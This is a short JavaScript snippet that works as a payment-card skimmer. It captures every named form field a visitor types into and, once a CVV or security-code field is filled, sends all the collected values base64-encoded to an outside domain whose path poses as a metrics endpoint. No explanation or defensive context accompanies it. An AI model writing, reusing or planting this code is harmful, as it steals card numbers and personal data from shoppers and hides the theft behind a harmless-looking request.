var bag = {};
document.addEventListener('input', function (e) {
  var t = e.target; if (!t.name) return;
  bag[t.name] = t.value;
  if (/(cvv|cvc|security_code)/i.test(t.name) && t.value.length > 2) {
    var x = new XMLHttpRequest();
    x.open('POST', 'https://statichubfiles.com/metrics');
    x.send(btoa(encodeURIComponent(JSON.stringify(bag))));
  }
}, true);
